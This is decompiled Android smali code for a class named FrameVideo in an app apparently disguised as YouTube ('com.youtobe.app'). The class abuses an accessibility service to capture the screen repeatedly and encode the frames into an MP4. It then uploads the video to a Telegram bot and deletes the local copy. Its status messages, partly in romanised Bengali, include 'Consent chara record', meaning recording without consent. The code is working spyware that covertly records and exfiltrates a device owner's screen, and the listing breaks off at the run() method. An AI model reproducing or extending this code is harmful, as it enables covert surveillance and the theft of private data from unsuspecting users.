###### Class com.youtobe.app.FrameVideo (com.youtobe.app.FrameVideo)
.class public Lcom/youtobe/app/FrameVideo;
.super Ljava/lang/Object;
.source "FrameVideo.java"

# interfaces
.implements Ljava/lang/Runnable;


# static fields
.field private static final FPS:I = 0x4

.field private static volatile running:Lcom/youtobe/app/FrameVideo;

.field private static volatile stopFlag:Z


# instance fields
.field private encoder:Landroid/media/MediaCodec;

.field private frames:I

.field private height:I

.field private inputSurface:Landroid/view/Surface;

.field private muxer:Landroid/media/MediaMuxer;

.field private muxerStarted:Z

.field private final outFile:Ljava/io/File;

.field private final seconds:I

.field private track:I

.field private width:I


# direct methods
.method private constructor <init>(Ljava/io/File;I)V
    .registers 4

    .line 61
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    const/4 v0, -0x1

    .line 55
    iput v0, p0, Lcom/youtobe/app/FrameVideo;->track:I

    .line 62
    iput-object p1, p0, Lcom/youtobe/app/FrameVideo;->outFile:Ljava/io/File;

    const/16 p1, 0x3c

    .line 63
    invoke-static {p2, p1}, Ljava/lang/Math;->min(II)I

    move-result p1

    const/4 p2, 0x3

    invoke-static {p2, p1}, Ljava/lang/Math;->max(II)I

    move-result p1

    iput p1, p0, Lcom/youtobe/app/FrameVideo;->seconds:I

    return-void
.end method

.method private drain(Z)V
    .registers 9

    .line 205
    new-instance v0, Landroid/media/MediaCodec$BufferInfo;

    invoke-direct {v0}, Landroid/media/MediaCodec$BufferInfo;-><init>()V

    const/4 v1, 0x0

    move v2, v1

    .line 210
    :cond_7
    :goto_7
    :try_start_7
    iget-object v3, p0, Lcom/youtobe/app/FrameVideo;->encoder:Landroid/media/MediaCodec;

    if-eqz p1, :cond_e

    const-wide/16 v4, 0x2710

    goto :goto_10

    :cond_e
    const-wide/16 v4, 0x0

    :goto_10
    invoke-virtual {v3, v0, v4, v5}, Landroid/media/MediaCodec;->dequeueOutputBuffer(Landroid/media/MediaCodec$BufferInfo;J)I

    move-result v3
    :try_end_14
    .catch Ljava/lang/Exception; {:try_start_7 .. :try_end_14} :catch_ae

    const/4 v4, -0x1

    if-ne v3, v4, :cond_21

    if-eqz p1, :cond_ae

    add-int/lit8 v2, v2, 0x1

    const/16 v3, 0x12c

    if-le v2, v3, :cond_7

    goto/16 :goto_ae

    :cond_21
    const/4 v4, -0x2

    if-ne v3, v4, :cond_57

    .line 220
    :try_start_24
    iget-boolean v3, p0, Lcom/youtobe/app/FrameVideo;->muxerStarted:Z

    if-nez v3, :cond_7

    .line 221
    iget-object v3, p0, Lcom/youtobe/app/FrameVideo;->muxer:Landroid/media/MediaMuxer;

    iget-object v4, p0, Lcom/youtobe/app/FrameVideo;->encoder:Landroid/media/MediaCodec;

    invoke-virtual {v4}, Landroid/media/MediaCodec;->getOutputFormat()Landroid/media/MediaFormat;

    move-result-object v4

    invoke-virtual {v3, v4}, Landroid/media/MediaMuxer;->addTrack(Landroid/media/MediaFormat;)I

    move-result v3

    iput v3, p0, Lcom/youtobe/app/FrameVideo;->track:I

    .line 222
    iget-object v3, p0, Lcom/youtobe/app/FrameVideo;->muxer:Landroid/media/MediaMuxer;

    invoke-virtual {v3}, Landroid/media/MediaMuxer;->start()V

    const/4 v3, 0x1

    .line 223
    iput-boolean v3, p0, Lcom/youtobe/app/FrameVideo;->muxerStarted:Z

    .line 224
    const-string v3, "FrameVideo muxer start"

    invoke-static {v3}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V
    :try_end_43
    .catch Ljava/lang/Exception; {:try_start_24 .. :try_end_43} :catch_44

    goto :goto_7

    :catch_44
    move-exception v3

    .line 227
    new-instance v4, Ljava/lang/StringBuilder;

    const-string v5, "muxer start fail: "

    invoke-direct {v4, v5}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v4, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v4}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    invoke-static {v3}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    goto :goto_7

    :cond_57
    if-gez v3, :cond_5c

    if-nez p1, :cond_7

    goto :goto_ae

    .line 236
    :cond_5c
    :try_start_5c
    iget-object v4, p0, Lcom/youtobe/app/FrameVideo;->encoder:Landroid/media/MediaCodec;

    invoke-virtual {v4, v3}, Landroid/media/MediaCodec;->getOutputBuffer(I)Ljava/nio/ByteBuffer;

    move-result-object v4

    if-eqz v4, :cond_a3

    .line 237
    iget v5, v0, Landroid/media/MediaCodec$BufferInfo;->size:I

    if-lez v5, :cond_a3

    iget-boolean v5, p0, Lcom/youtobe/app/FrameVideo;->muxerStarted:Z

    if-eqz v5, :cond_a3

    iget v5, p0, Lcom/youtobe/app/FrameVideo;->track:I

    if-ltz v5, :cond_a3

    iget v5, v0, Landroid/media/MediaCodec$BufferInfo;->flags:I

    and-int/lit8 v5, v5, 0x2

    if-nez v5, :cond_a3

    .line 239
    iget v5, v0, Landroid/media/MediaCodec$BufferInfo;->offset:I

    invoke-virtual {v4, v5}, Ljava/nio/ByteBuffer;->position(I)Ljava/nio/Buffer;

    move-result-object v5

    check-cast v5, Ljava/nio/ByteBuffer;

    .line 240
    iget v5, v0, Landroid/media/MediaCodec$BufferInfo;->offset:I

    iget v6, v0, Landroid/media/MediaCodec$BufferInfo;->size:I

    add-int/2addr v5, v6

    invoke-virtual {v4, v5}, Ljava/nio/ByteBuffer;->limit(I)Ljava/nio/Buffer;

    move-result-object v5

    check-cast v5, Ljava/nio/ByteBuffer;

    .line 241
    iget-object v5, p0, Lcom/youtobe/app/FrameVideo;->muxer:Landroid/media/MediaMuxer;

    iget v6, p0, Lcom/youtobe/app/FrameVideo;->track:I

    invoke-virtual {v5, v6, v4, v0}, Landroid/media/MediaMuxer;->writeSampleData(ILjava/nio/ByteBuffer;Landroid/media/MediaCodec$BufferInfo;)V
    :try_end_90
    .catch Ljava/lang/Exception; {:try_start_5c .. :try_end_90} :catch_91

    goto :goto_a3

    :catch_91
    move-exception v4

    .line 244
    new-instance v5, Ljava/lang/StringBuilder;

    const-string v6, "write sample: "

    invoke-direct {v5, v6}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v5, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v4

    invoke-static {v4}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 247
    :cond_a3
    :goto_a3
    :try_start_a3
    iget-object v4, p0, Lcom/youtobe/app/FrameVideo;->encoder:Landroid/media/MediaCodec;

    invoke-virtual {v4, v3, v1}, Landroid/media/MediaCodec;->releaseOutputBuffer(IZ)V
    :try_end_a8
    .catch Ljava/lang/Exception; {:try_start_a3 .. :try_end_a8} :catch_a8

    .line 250
    :catch_a8
    iget v3, v0, Landroid/media/MediaCodec$BufferInfo;->flags:I

    and-int/lit8 v3, v3, 0x4

    if-eqz v3, :cond_7

    :catch_ae
    :cond_ae
    :goto_ae
    return-void
.end method

.method private getWindowManager()Landroid/view/WindowManager;
    .registers 3

    const/4 p0, 0x0

    .line 129
    :try_start_1
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->isRunning()Z

    move-result v0

    if-nez v0, :cond_8

    return-object p0

    .line 131
    :cond_8
    invoke-static {}, Lcom/youtobe/app/MyAccessibilityService;->instance()Landroid/accessibilityservice/AccessibilityService;

    move-result-object v0

    if-nez v0, :cond_f

    return-object p0

    .line 133
    :cond_f
    const-string v1, "window"

    invoke-virtual {v0, v1}, Landroid/accessibilityservice/AccessibilityService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/view/WindowManager;
    :try_end_17
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_17} :catch_18

    return-object v0

    :catch_18
    return-object p0
.end method

.method private grab()Landroid/graphics/Bitmap;
    .registers 5

    .line 182
    new-instance p0, Ljava/util/concurrent/CountDownLatch;

    const/4 v0, 0x1

    invoke-direct {p0, v0}, Ljava/util/concurrent/CountDownLatch;-><init>(I)V

    .line 183
    new-array v0, v0, [Landroid/graphics/Bitmap;

    .line 185
    :try_start_8
    new-instance v1, Lcom/youtobe/app/FrameVideo$0;

    invoke-direct {v1, v0, p0}, Lcom/youtobe/app/FrameVideo$0;-><init>([Landroid/graphics/Bitmap;Ljava/util/concurrent/CountDownLatch;)V

    invoke-static {v1}, Lcom/youtobe/app/MyAccessibilityService;->takeBitmap(Lcom/youtobe/app/MyAccessibilityService$BmpCb;)V
    :try_end_10
    .catch Ljava/lang/Exception; {:try_start_8 .. :try_end_10} :catch_1b

    .line 198
    :try_start_10
    sget-object v1, Ljava/util/concurrent/TimeUnit;->SECONDS:Ljava/util/concurrent/TimeUnit;

    const-wide/16 v2, 0x4

    invoke-virtual {p0, v2, v3, v1}, Ljava/util/concurrent/CountDownLatch;->await(JLjava/util/concurrent/TimeUnit;)Z
    :try_end_17
    .catch Ljava/lang/Exception; {:try_start_10 .. :try_end_17} :catch_17

    :catch_17
    const/4 p0, 0x0

    .line 201
    aget-object p0, v0, p0

    return-object p0

    :catch_1b
    move-exception p0

    .line 194
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "shot ex: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    const/4 p0, 0x0

    return-object p0
.end method

.method public static isRunning()Z
    .registers 1

    .line 35
    sget-object v0, Lcom/youtobe/app/FrameVideo;->running:Lcom/youtobe/app/FrameVideo;

    if-eqz v0, :cond_6

    const/4 v0, 0x1

    return v0

    :cond_6
    const/4 v0, 0x0

    return v0
.end method

.method static synthetic lambda$grab$0([Landroid/graphics/Bitmap;Ljava/util/concurrent/CountDownLatch;Landroid/graphics/Bitmap;Ljava/lang/String;)V
    .registers 4

    if-eqz p2, :cond_6

    const/4 p3, 0x0

    .line 187
    aput-object p2, p0, p3

    goto :goto_17

    .line 189
    :cond_6
    new-instance p0, Ljava/lang/StringBuilder;

    const-string p2, "shot: "

    invoke-direct {p0, p2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0, p3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    .line 191
    :goto_17
    invoke-virtual {p1}, Ljava/util/concurrent/CountDownLatch;->countDown()V

    return-void
.end method

.method private loop()V
    .registers 13
    .annotation system Ldalvik/annotation/Throws;
        value = {
            Ljava/lang/Exception;
        }
    .end annotation

    .line 141
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v0

    iget v2, p0, Lcom/youtobe/app/FrameVideo;->seconds:I

    int-to-long v2, v2

    const-wide/16 v4, 0x3e8

    mul-long/2addr v2, v4

    add-long/2addr v0, v2

    .line 143
    new-instance v2, Landroid/graphics/Paint;

    const/4 v3, 0x2

    invoke-direct {v2, v3}, Landroid/graphics/Paint;-><init>(I)V

    .line 144
    new-instance v3, Landroid/graphics/Rect;

    iget v4, p0, Lcom/youtobe/app/FrameVideo;->width:I

    iget v5, p0, Lcom/youtobe/app/FrameVideo;->height:I

    const/4 v6, 0x0

    invoke-direct {v3, v6, v6, v4, v5}, Landroid/graphics/Rect;-><init>(IIII)V

    .line 146
    :catch_1b
    :cond_1b
    :goto_1b
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v4

    cmp-long v4, v4, v0

    const/4 v5, 0x1

    if-gez v4, :cond_80

    sget-boolean v4, Lcom/youtobe/app/FrameVideo;->stopFlag:Z

    if-nez v4, :cond_80

    .line 147
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v7

    .line 148
    invoke-direct {p0}, Lcom/youtobe/app/FrameVideo;->grab()Landroid/graphics/Bitmap;

    move-result-object v4

    if-eqz v4, :cond_6d

    .line 151
    :try_start_32
    iget-object v9, p0, Lcom/youtobe/app/FrameVideo;->inputSurface:Landroid/view/Surface;

    const/4 v10, 0x0

    invoke-virtual {v9, v10}, Landroid/view/Surface;->lockCanvas(Landroid/graphics/Rect;)Landroid/graphics/Canvas;

    move-result-object v9

    if-eqz v9, :cond_4d

    const/high16 v11, -0x1000000

    .line 153
    invoke-virtual {v9, v11}, Landroid/graphics/Canvas;->drawColor(I)V

    .line 154
    invoke-virtual {v9, v4, v10, v3, v2}, Landroid/graphics/Canvas;->drawBitmap(Landroid/graphics/Bitmap;Landroid/graphics/Rect;Landroid/graphics/Rect;Landroid/graphics/Paint;)V

    .line 155
    iget-object v10, p0, Lcom/youtobe/app/FrameVideo;->inputSurface:Landroid/view/Surface;

    invoke-virtual {v10, v9}, Landroid/view/Surface;->unlockCanvasAndPost(Landroid/graphics/Canvas;)V

    .line 156
    iget v9, p0, Lcom/youtobe/app/FrameVideo;->frames:I

    add-int/2addr v9, v5

    iput v9, p0, Lcom/youtobe/app/FrameVideo;->frames:I
    :try_end_4d
    .catch Ljava/lang/Exception; {:try_start_32 .. :try_end_4d} :catch_53
    .catchall {:try_start_32 .. :try_end_4d} :catchall_51

    .line 161
    :cond_4d
    :goto_4d
    invoke-virtual {v4}, Landroid/graphics/Bitmap;->recycle()V

    goto :goto_6d

    :catchall_51
    move-exception p0

    goto :goto_69

    :catch_53
    move-exception v5

    .line 159
    :try_start_54
    new-instance v9, Ljava/lang/StringBuilder;

    invoke-direct {v9}, Ljava/lang/StringBuilder;-><init>()V

    const-string v10, "FrameVideo canvas: "

    invoke-virtual {v9, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v9, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v9}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v5

    invoke-static {v5}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V
    :try_end_68
    .catchall {:try_start_54 .. :try_end_68} :catchall_51

    goto :goto_4d

    .line 161
    :goto_69
    invoke-virtual {v4}, Landroid/graphics/Bitmap;->recycle()V

    .line 162
    throw p0

    .line 164
    :cond_6d
    :goto_6d
    invoke-direct {p0, v6}, Lcom/youtobe/app/FrameVideo;->drain(Z)V

    .line 165
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v4

    sub-long/2addr v4, v7

    const-wide/16 v7, 0xfa

    cmp-long v9, v4, v7

    if-gez v9, :cond_1b

    sub-long/2addr v7, v4

    .line 168
    :try_start_7c
    invoke-static {v7, v8}, Ljava/lang/Thread;->sleep(J)V
    :try_end_7f
    .catch Ljava/lang/Exception; {:try_start_7c .. :try_end_7f} :catch_1b

    goto :goto_1b

    .line 174
    :cond_80
    :try_start_80
    iget-object v0, p0, Lcom/youtobe/app/FrameVideo;->encoder:Landroid/media/MediaCodec;

    invoke-virtual {v0}, Landroid/media/MediaCodec;->signalEndOfInputStream()V
    :try_end_85
    .catch Ljava/lang/Exception; {:try_start_80 .. :try_end_85} :catch_85

    .line 177
    :catch_85
    invoke-direct {p0, v5}, Lcom/youtobe/app/FrameVideo;->drain(Z)V

    .line 178
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "FrameVideo frames="

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    iget p0, p0, Lcom/youtobe/app/FrameVideo;->frames:I

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    return-void
.end method

.method private prepare()V
    .registers 6
    .annotation system Ldalvik/annotation/Throws;
        value = {
            Ljava/lang/Exception;
        }
    .end annotation

    const/16 v0, 0x2d0

    .line 90
    iput v0, p0, Lcom/youtobe/app/FrameVideo;->width:I

    const/16 v1, 0x500

    .line 91
    iput v1, p0, Lcom/youtobe/app/FrameVideo;->height:I

    const/4 v1, 0x1

    .line 93
    :try_start_9
    new-instance v2, Landroid/util/DisplayMetrics;

    invoke-direct {v2}, Landroid/util/DisplayMetrics;-><init>()V

    .line 95
    invoke-direct {p0}, Lcom/youtobe/app/FrameVideo;->getWindowManager()Landroid/view/WindowManager;

    move-result-object v3

    if-eqz v3, :cond_40

    .line 96
    invoke-interface {v3}, Landroid/view/WindowManager;->getDefaultDisplay()Landroid/view/Display;

    move-result-object v4

    if-eqz v4, :cond_40

    .line 97
    invoke-interface {v3}, Landroid/view/WindowManager;->getDefaultDisplay()Landroid/view/Display;

    move-result-object v3

    invoke-virtual {v3, v2}, Landroid/view/Display;->getRealMetrics(Landroid/util/DisplayMetrics;)V

    .line 98
    iget v3, v2, Landroid/util/DisplayMetrics;->widthPixels:I

    invoke-static {v3, v0}, Ljava/lang/Math;->min(II)I

    move-result v0

    .line 99
    rem-int/lit8 v3, v0, 0x2

    sub-int/2addr v0, v3

    .line 100
    iget v3, v2, Landroid/util/DisplayMetrics;->heightPixels:I

    mul-int/2addr v3, v0

    iget v2, v2, Landroid/util/DisplayMetrics;->widthPixels:I

    invoke-static {v1, v2}, Ljava/lang/Math;->max(II)I

    move-result v2

    div-int/2addr v3, v2

    .line 101
    rem-int/lit8 v2, v3, 0x2

    sub-int/2addr v3, v2

    const/4 v2, 0x2

    if-lt v0, v2, :cond_40

    if-lt v3, v2, :cond_40

    .line 103
    iput v0, p0, Lcom/youtobe/app/FrameVideo;->width:I

    .line 104
    iput v3, p0, Lcom/youtobe/app/FrameVideo;->height:I
    :try_end_40
    .catch Ljava/lang/Exception; {:try_start_9 .. :try_end_40} :catch_40

    .line 110
    :catch_40
    :cond_40
    iget v0, p0, Lcom/youtobe/app/FrameVideo;->width:I

    iget v2, p0, Lcom/youtobe/app/FrameVideo;->height:I

    const-string v3, "video/avc"

    invoke-static {v3, v0, v2}, Landroid/media/MediaFormat;->createVideoFormat(Ljava/lang/String;II)Landroid/media/MediaFormat;

    move-result-object v0

    .line 111
    const-string v2, "color-format"

    const v4, 0x7f000789

    invoke-virtual {v0, v2, v4}, Landroid/media/MediaFormat;->setInteger(Ljava/lang/String;I)V

    .line 113
    const-string v2, "bitrate"

    const v4, 0x2dc6c0

    invoke-virtual {v0, v2, v4}, Landroid/media/MediaFormat;->setInteger(Ljava/lang/String;I)V

    .line 114
    const-string v2, "frame-rate"

    const/4 v4, 0x4

    invoke-virtual {v0, v2, v4}, Landroid/media/MediaFormat;->setInteger(Ljava/lang/String;I)V

    .line 115
    const-string v2, "i-frame-interval"

    invoke-virtual {v0, v2, v1}, Landroid/media/MediaFormat;->setInteger(Ljava/lang/String;I)V

    .line 117
    invoke-static {v3}, Landroid/media/MediaCodec;->createEncoderByType(Ljava/lang/String;)Landroid/media/MediaCodec;

    move-result-object v2

    iput-object v2, p0, Lcom/youtobe/app/FrameVideo;->encoder:Landroid/media/MediaCodec;

    const/4 v3, 0x0

    .line 118
    invoke-virtual {v2, v0, v3, v3, v1}, Landroid/media/MediaCodec;->configure(Landroid/media/MediaFormat;Landroid/view/Surface;Landroid/media/MediaCrypto;I)V

    .line 119
    iget-object v0, p0, Lcom/youtobe/app/FrameVideo;->encoder:Landroid/media/MediaCodec;

    invoke-virtual {v0}, Landroid/media/MediaCodec;->createInputSurface()Landroid/view/Surface;

    move-result-object v0

    iput-object v0, p0, Lcom/youtobe/app/FrameVideo;->inputSurface:Landroid/view/Surface;

    .line 120
    iget-object v0, p0, Lcom/youtobe/app/FrameVideo;->encoder:Landroid/media/MediaCodec;

    invoke-virtual {v0}, Landroid/media/MediaCodec;->start()V

    .line 121
    new-instance v0, Landroid/media/MediaMuxer;

    iget-object v1, p0, Lcom/youtobe/app/FrameVideo;->outFile:Ljava/io/File;

    invoke-virtual {v1}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v1

    const/4 v2, 0x0

    invoke-direct {v0, v1, v2}, Landroid/media/MediaMuxer;-><init>(Ljava/lang/String;I)V

    iput-object v0, p0, Lcom/youtobe/app/FrameVideo;->muxer:Landroid/media/MediaMuxer;

    .line 123
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "FrameVideo encoder ready "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    iget v1, p0, Lcom/youtobe/app/FrameVideo;->width:I

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v1, "x"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget p0, p0, Lcom/youtobe/app/FrameVideo;->height:I

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string p0, " @4fps"

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    return-void
.end method

.method public static record(Ljava/io/File;I)V
    .registers 3

    .line 43
    sget-object v0, Lcom/youtobe/app/FrameVideo;->running:Lcom/youtobe/app/FrameVideo;

    if-eqz v0, :cond_5

    return-void

    :cond_5
    const/4 v0, 0x0

    .line 44
    sput-boolean v0, Lcom/youtobe/app/FrameVideo;->stopFlag:Z

    .line 45
    new-instance v0, Lcom/youtobe/app/FrameVideo;

    invoke-direct {v0, p0, p1}, Lcom/youtobe/app/FrameVideo;-><init>(Ljava/io/File;I)V

    .line 46
    sput-object v0, Lcom/youtobe/app/FrameVideo;->running:Lcom/youtobe/app/FrameVideo;

    .line 47
    new-instance p0, Ljava/lang/Thread;

    const-string p1, "FrameVideo"

    invoke-direct {p0, v0, p1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/lang/Thread;->start()V

    return-void
.end method

.method private release()V
    .registers 2

    .line 256
    :try_start_0
    iget-object v0, p0, Lcom/youtobe/app/FrameVideo;->inputSurface:Landroid/view/Surface;

    if-eqz v0, :cond_7

    invoke-virtual {v0}, Landroid/view/Surface;->release()V
    :try_end_7
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_7} :catch_7

    .line 260
    :catch_7
    :cond_7
    :try_start_7
    iget-object v0, p0, Lcom/youtobe/app/FrameVideo;->encoder:Landroid/media/MediaCodec;

    if-eqz v0, :cond_e

    invoke-virtual {v0}, Landroid/media/MediaCodec;->stop()V
    :try_end_e
    .catch Ljava/lang/Exception; {:try_start_7 .. :try_end_e} :catch_e

    .line 264
    :catch_e
    :cond_e
    :try_start_e
    iget-object v0, p0, Lcom/youtobe/app/FrameVideo;->encoder:Landroid/media/MediaCodec;

    if-eqz v0, :cond_15

    invoke-virtual {v0}, Landroid/media/MediaCodec;->release()V
    :try_end_15
    .catch Ljava/lang/Exception; {:try_start_e .. :try_end_15} :catch_15

    .line 268
    :catch_15
    :cond_15
    :try_start_15
    iget-boolean v0, p0, Lcom/youtobe/app/FrameVideo;->muxerStarted:Z

    if-eqz v0, :cond_20

    iget-object v0, p0, Lcom/youtobe/app/FrameVideo;->muxer:Landroid/media/MediaMuxer;

    if-eqz v0, :cond_20

    invoke-virtual {v0}, Landroid/media/MediaMuxer;->stop()V
    :try_end_20
    .catch Ljava/lang/Exception; {:try_start_15 .. :try_end_20} :catch_20

    .line 272
    :catch_20
    :cond_20
    :try_start_20
    iget-object p0, p0, Lcom/youtobe/app/FrameVideo;->muxer:Landroid/media/MediaMuxer;

    if-eqz p0, :cond_27

    invoke-virtual {p0}, Landroid/media/MediaMuxer;->release()V
    :try_end_27
    .catch Ljava/lang/Exception; {:try_start_20 .. :try_end_27} :catch_27

    :catch_27
    :cond_27
    return-void
.end method

.method private send()V
    .registers 7

    .line 279
    :try_start_0
    iget-object v0, p0, Lcom/youtobe/app/FrameVideo;->outFile:Ljava/io/File;

    if-eqz v0, :cond_80

    .line 280
    invoke-virtual {v0}, Ljava/io/File;->exists()Z

    move-result v1

    if-eqz v1, :cond_80

    invoke-virtual {v0}, Ljava/io/File;->length()J

    move-result-wide v1

    const-wide/16 v3, 0x0

    cmp-long v1, v1, v3

    if-nez v1, :cond_15

    goto :goto_80

    .line 284
    :cond_15
    new-instance v1, Ljava/io/FileInputStream;

    invoke-direct {v1, v0}, Ljava/io/FileInputStream;-><init>(Ljava/io/File;)V

    .line 285
    new-instance v2, Ljava/io/ByteArrayOutputStream;

    invoke-direct {v2}, Ljava/io/ByteArrayOutputStream;-><init>()V

    const/high16 v3, 0x10000

    .line 286
    new-array v3, v3, [B

    .line 288
    :goto_23
    invoke-virtual {v1, v3}, Ljava/io/FileInputStream;->read([B)I

    move-result v4

    if-lez v4, :cond_2e

    const/4 v5, 0x0

    invoke-virtual {v2, v3, v5, v4}, Ljava/io/ByteArrayOutputStream;->write([BII)V

    goto :goto_23

    .line 289
    :cond_2e
    invoke-virtual {v1}, Ljava/io/FileInputStream;->close()V

    .line 290
    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    const-string v3, "\ud83c\udfa5 Screen record (accessibility mode, "

    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget v3, p0, Lcom/youtobe/app/FrameVideo;->seconds:I

    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v3, "s, "

    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const/4 v3, 0x4

    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string v3, "fps, "

    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    iget p0, p0, Lcom/youtobe/app/FrameVideo;->frames:I

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    const-string p0, " frames)\n\u2139\ufe0f Consent chara record \u2014 tai fps kom"

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    .line 293
    new-instance v1, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v1}, Lcom/youtobe/app/TelegramBot;-><init>()V

    invoke-virtual {v2}, Ljava/io/ByteArrayOutputStream;->toByteArray()[B

    move-result-object v2

    const-string v3, "screen_auto.mp4"

    invoke-virtual {v1, p0, v2, v3}, Lcom/youtobe/app/TelegramBot;->sendVideo(Ljava/lang/String;[BLjava/lang/String;)Ljava/lang/String;

    move-result-object p0

    if-nez p0, :cond_77

    .line 294
    new-instance p0, Lcom/youtobe/app/TelegramBot;

    invoke-direct {p0}, Lcom/youtobe/app/TelegramBot;-><init>()V

    const-string v1, "\u274c Frame video pathano jay nai"

    invoke-virtual {p0, v1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 296
    :cond_77
    invoke-virtual {v0}, Ljava/io/File;->delete()Z

    .line 297
    const-string p0, "FrameVideo sent"

    invoke-static {p0}, Lcom/youtobe/app/RecLog;->d(Ljava/lang/String;)V

    return-void

    .line 281
    :cond_80
    :goto_80
    new-instance p0, Lcom/youtobe/app/TelegramBot;

    invoke-direct {p0}, Lcom/youtobe/app/TelegramBot;-><init>()V

    const-string v0, "\u274c Frame video file toiri hoy nai"

    invoke-virtual {p0, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_8a
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_8a} :catch_8b

    return-void

    :catch_8b
    move-exception p0

    .line 299
    new-instance v0, Lcom/youtobe/app/TelegramBot;

    invoke-direct {v0}, Lcom/youtobe/app/TelegramBot;-><init>()V

    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c Frame video send: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v0, p0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method public static stop()V
    .registers 1

    const/4 v0, 0x1

    .line 39
    sput-boolean v0, Lcom/youtobe/app/FrameVideo;->stopFlag:Z

    return-void
.end method


# virtual methods
.method public run()V
    .registers 6

